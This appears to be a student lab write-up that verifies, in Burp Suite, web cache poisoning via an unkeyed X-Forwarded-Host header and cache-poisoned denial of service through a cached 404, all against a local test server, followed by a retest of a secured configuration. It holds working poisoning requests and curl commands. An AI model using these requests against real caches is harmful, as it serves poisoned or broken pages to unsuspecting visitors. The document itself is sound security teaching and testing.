# Burp Suite Community Edition Verification

**Work package 02 — Vulnerability Research (Ilvina Akhmetzianova)**

This document explains how to reproduce both scenarios manually in Burp Suite
Community Edition and records the verification that was actually captured.

Burp Suite Community Edition `v2026.7.2` was launched on the Kali VM in the
isolated virtual display used for screenshots. No external targets were used:
all requests go to `http://127.0.0.1:8088`.

## 1. Preparation

1. Deploy the vulnerable environment and clear the cache:
   ```bash
   cd ~/web-cache-poisoning-ncs
   ./scripts/deploy.sh vulnerable
   ./scripts/reset-cache.sh
   ```
2. Start Burp Suite (menu entry or `burpsuite`). Accept the terms, choose
   **Temporary project in memory → Use Burp defaults → Start Burp**.
3. Check **Proxy → Intercept** shows *Intercept is off* and open
   **Proxy → HTTP history**. The default listener is `127.0.0.1:8080`.
4. Send the lab requests through Burp with cURL:
   ```bash
   # Scenario A: attacker request
   curl -x http://127.0.0.1:8080 -H 'X-Forwarded-Host: campus-notices.example' \
        -A burp-attacker http://127.0.0.1:8088/
   # Scenario A: independent visitor
   curl -x http://127.0.0.1:8080 -A burp-victim http://127.0.0.1:8088/
   ```
   Both requests appear in **HTTP history**.

## 2. Scenario A in Burp Repeater

1. In **HTTP history**, right-click the attacker request (User-Agent
   `burp-attacker`) and choose **Send to Repeater** (Ctrl+R).
2. Open the **Repeater** tab. The request contains:
   ```http
   GET / HTTP/1.1
   Host: 127.0.0.1:8088
   User-Agent: burp-attacker
   Accept: */*
   X-Forwarded-Host: campus-notices.example
   Connection: keep-alive
   ```
3. Press **Send**. The response is `HTTP/1.1 200 OK` with
   `X-Cache-Status: MISS` (cold cache) or `HIT` (entry already stored) and
   `X-Lab-Mode: vulnerable`.
4. Search the response for `campus-notices.example`. Burp highlights the
   permanent link:
   ```html
   <code id="canonical-link">http://campus-notices.example/</code>
   ```
5. Close the tab and right-click the `burp-victim` request in HTTP history →
   **Send to Repeater** → **Send**. The victim request has **no**
   `X-Forwarded-Host` header, yet the response has `X-Cache-Status: HIT`, the
   same `X-Rendered-At` timestamp as the attacker response, and the same
   poisoned permanent link.

**Captured evidence**

| File | What it shows |
|---|---|
| `docs/screenshots/27_burpsuite_repeater_poisoned_link.png` | Repeater tab with the `X-Forwarded-Host` request and the response HTML highlighting `http://campus-notices.example/` |
| `docs/screenshots/28_burpsuite_http_history_hit.png` | HTTP history with the independent `burp-victim` request selected; response headers include `X-Cache-Status: HIT`, `X-Rendered-At`, `Cache-Control: public, max-age=300` |

## 3. Scenario B in Burp Repeater (manual steps)

1. Switch the lab to the vulnerable environment and clear the cache:
   ```bash
   ./scripts/deploy.sh vulnerable
   ./scripts/reset-cache.sh
   ```
2. In Burp Repeater, create a request for the invalid notice:
   ```http
   GET /notice?id=999 HTTP/1.1
   Host: 127.0.0.1:8088
   User-Agent: burp-attacker
   Accept: */*
   Connection: close
   ```
   Press **Send**. Expected: `HTTP/1.1 404 NOT FOUND`,
   `X-Cache-Status: MISS`, HTML with `Notice #999 does not exist on the notice
   board.` and **no** `Cache-Control` header.
3. Change the request target to the valid notice and press **Send**:
   ```http
   GET /notice?id=1 HTTP/1.1
   ```
   Expected: `HTTP/1.1 404 NOT FOUND`, `X-Cache-Status: HIT`, the same error
   message mentioning `#999`, and the same `X-Rendered-At` as the first
   response. The valid notice is unavailable.
4. To recover, run `./scripts/reset-cache.sh` (or wait for the TTL), then send
   `GET /notice?id=1` again: `HTTP/1.1 200 OK`, `X-Cache-Status: MISS`, and the
   legitimate heading "Library extended hours during the exam period".

> Note: the captured Burp screenshots cover Scenario A. Scenario B was verified
> with cURL (`12_cpdos_curl_attack_victim.png`) and the observer page
> (`13_observer_cpdos_blocked.png`); the Repeater steps above follow the same
> two-request sequence and can be captured manually if a Burp screenshot for
> Scenario B is required.

## 4. Scenario A retest in the secure environment

After `./scripts/deploy.sh secure` and `./scripts/reset-cache.sh`:

1. Send the same Repeater request with `X-Forwarded-Host: campus-notices.example`.
   Expected: `200 OK`, `X-Cache-Status: MISS`, `X-Lab-Mode: secure`, and the
   permanent link remains `http://127.0.0.1:8088/`.
2. Send the request again without the header. Expected: `200 OK`,
   `X-Cache-Status: HIT`, permanent link `http://127.0.0.1:8088/`.
3. Change the `Host` header to `campus-notices.example` (Burp: Repeater →
   change `Host`, or Proxy interception). Expected: the connection is closed
   without a response (Nginx default server `return 444`). The cache is not
   affected.

## 5. Screenshot checklist (optional manual captures)

The following additional screenshots can be taken by a team member during the
video recording if desired:

- [ ] Burp Repeater showing Scenario B: `GET /notice?id=999` → 404 MISS.
- [ ] Burp Repeater showing Scenario B victim: `GET /notice?id=1` → 404 HIT.
- [ ] Burp Repeater showing the secure retest of Scenario A (`X-Lab-Mode: secure`, clean link).
- [ ] Burp Proxy → Intercept showing the `Host: campus-notices.example` request closed by Nginx in secure mode.

All mandatory evidence is already present in `docs/screenshots/` using real
cURL, browser, Nginx log and Burp Repeater captures.
